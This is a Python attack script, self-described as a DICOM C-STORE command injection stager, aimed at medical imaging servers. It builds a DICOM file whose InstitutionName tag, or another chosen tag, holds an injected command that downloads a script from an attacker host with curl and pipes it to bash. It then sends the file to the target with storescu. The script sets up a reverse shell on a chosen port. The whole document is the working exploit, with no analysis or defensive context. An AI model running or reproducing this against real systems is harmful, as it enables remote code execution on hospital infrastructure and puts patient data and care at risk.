import argparse
import subprocess
import numpy as np
from pydicom.dataset import FileDataset, FileMetaDataset
from pydicom.uid import ExplicitVRLittleEndian, SecondaryCaptureImageStorage, generate_uid


def main():
    parser = argparse.ArgumentParser(description="DICOM C-STORE command injection stager")
    parser.add_argument("-t", "--target", required=True, help="Target DICOM IP")
    parser.add_argument("--port", type=int, default=11112, help="Target DICOM port (default: 11112)")
    parser.add_argument("--aec", required=True, help="Called AE title")
    parser.add_argument("--aet", required=True, help="Calling AE title")
    parser.add_argument("--lhost", required=True, help="Attacker IP reachable by target")
    parser.add_argument("--http-port", type=int, default=8000, help="HTTP server port serving payload (default: 8000)")
    parser.add_argument("--rport", type=int, default=9001, help="Reverse shell port (default: 9001)")
    parser.add_argument("--script-name", default="shell", help="Script filename hosted over HTTP (default: shell)")
    parser.add_argument("--tag", default="InstitutionName", help="Target DICOM tag (default: InstitutionName)")
    parser.add_argument("-o", "--output", default="rev.dcm", help="Output DICOM file path (default: rev.dcm)")
    args = parser.parse_args()

    meta = FileMetaDataset()
    meta.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
    meta.MediaStorageSOPInstanceUID = generate_uid()
    meta.TransferSyntaxUID = ExplicitVRLittleEndian
    meta.ImplementationClassUID = generate_uid()

    ds = FileDataset(args.output, {}, file_meta=meta, preamble=b"\x00" * 128)
    ds.is_little_endian = True
    ds.is_implicit_VR = False

    ds.SOPClassUID = meta.MediaStorageSOPClassUID
    ds.SOPInstanceUID = meta.MediaStorageSOPInstanceUID
    ds.StudyInstanceUID = generate_uid()
    ds.SeriesInstanceUID = generate_uid()
    ds.Modality = "OT"
    ds.PatientName = "Test^Patient"
    ds.PatientID = "12345"

    payload = f"x;curl -s http://{args.lhost}:{args.http_port}/{args.script_name}|bash;"
    setattr(ds, args.tag, payload)

    arr = np.zeros((16, 16), dtype=np.uint8)
    ds.Rows, ds.Columns = arr.shape
    ds.SamplesPerPixel = 1
    ds.PhotometricInterpretation = "MONOCHROME2"
    ds.BitsAllocated = 8
    ds.BitsStored = 8
    ds.HighBit = 7
    ds.PixelRepresentation = 0
    ds.PixelData = arr.tobytes()

    ds.save_as(args.output, write_like_original=False)

    cmd = ["storescu", "-aec", args.aec, "-aet", args.aet, args.target, str(args.port), args.output]
    res = subprocess.run(cmd, capture_output=True, text=True)
    print(f"[*] Target: {args.target}:{args.port} | Tag: {args.tag} | Return: {res.returncode}")
    if res.stdout:
        print(res.stdout.strip())
    if res.stderr:
        print(res.stderr.strip())


if __name__ == "__main__":
    main()